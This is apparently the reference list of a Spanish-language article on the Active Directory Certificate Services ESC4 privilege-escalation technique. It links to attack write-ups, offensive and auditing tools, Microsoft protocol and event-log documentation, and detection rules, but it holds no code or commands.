- [ESC4 en InternalAllTheThings](https://swisskyrepo.github.io/InternalAllTheThings/active-directory/ad-adcs-esc04/)
- [GOAD - part 6 - ADCS, de Mayfly](https://mayfly277.github.io/posts/GOADv2-pwning-part6/)
- [ADCS: Playing with ESC4, de Matthew Creel en Fortalice (copia en archive.org)](https://web.archive.org/web/20250114160034/https://www.fortalicesolutions.com/posts/adcs-playing-with-esc4)
- [Abusing Weak ACL on Certificate Templates, de daem0nc0re](https://github.com/daem0nc0re/Abusing_Weak_ACL_on_Certificate_Templates)
- [StandIn, de FuzzySecurity](https://github.com/FuzzySecurity/StandIn)
- [AD CS: The Certified Pre-Owned Attacks, en HTTP418 InfoSec](https://http418infosec.com/ad-cs-the-certified-pre-owned-attacks)
- [Abusing Active Directory Certificate Services - Part 2, de Black Hills Information Security](https://www.blackhillsinfosec.com/abusing-active-directory-certificate-services-part-2/)
- [AD CS 102: How to Detect and Mitigate ESC4 Attacks, de BeyondTrust](https://www.beyondtrust.com/blog/entry/esc4-attacks)
- [Certipy 2.0, de Oliver Lyak](https://research.ifcr.dk/certipy-2-0-bloodhound-new-escalations-shadow-credentials-golden-certificates-and-more-34d1c26f0dc6)
- [bloodyAD](https://github.com/CravateRouge/bloodyAD)
- [Administering Certificate Templates, de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc725621%28v=ws.10%29)
- [El contenedor de plantillas en MS-WCCE, de Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44)
- [El atributo msPKI-Certificate-Name-Flag en MS-CRTD, de Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-crtd/1192823c-d839-4bc3-9b6b-fa8c53507ae1)
- [El atributo msPKI-Enrollment-Flag en MS-CRTD, de Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-crtd/ec71fd43-61c2-407b-83c9-b52272dec8a1)
- [KB5014754: Certificate-based authentication changes on Windows domain controllers, de Microsoft](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [Securing PKI: Appendix A: Events to Monitor, de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/dn786423%28v=ws.11%29)
- [Securing PKI: Monitoring Public Key Infrastructure, de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/dn786432%28v=ws.11%29)
- [Requisitos de los descriptores de seguridad en MS-ADTS, de Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/e42f988c-72a0-4f8d-a705-7235eac175d9)
- [El evento 5136 en la documentación de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-5136)
- [El evento 4662 en la documentación de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4662)
- [El evento 4768 en la documentación de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [Evaluaciones de postura de certificados de Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [How to get request statistics by template in PowerShell, del blog de PKI de Microsoft](https://learn.microsoft.com/en-us/archive/blogs/pki/how-to-get-request-statistics-by-template-in-powershell)
- [ADCS Certificate Template Configuration Vulnerability, regla de Sigma](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_adcs_certificate_template_configuration_vulnerability.yml)
- [Windows Steal Authentication Certificates - ESC1 Abuse, de Splunk Threat Research](https://research.splunk.com/endpoint/cbe761fc-d945-4c8c-a71d-e26d12255d32/)
- [kvno en la documentación de MIT Kerberos](https://web.mit.edu/kerberos/krb5-latest/doc/user/user_commands/kvno.html)
- [Locksmith](https://github.com/jakehildreth/Locksmith)
- [RustHound-CE](https://github.com/g0h4n/RustHound-CE)
- [SharpHound Community Edition, en la documentación de BloodHound](https://bloodhound.specterops.io/collect-data/ce-collection/sharphound-flags)
- [GOAD, de Orange Cyberdefense](https://github.com/Orange-Cyberdefense/GOAD)
- [Módulo de ADCS para Ludus](https://github.com/badsectorlabs/ludus_adcs)
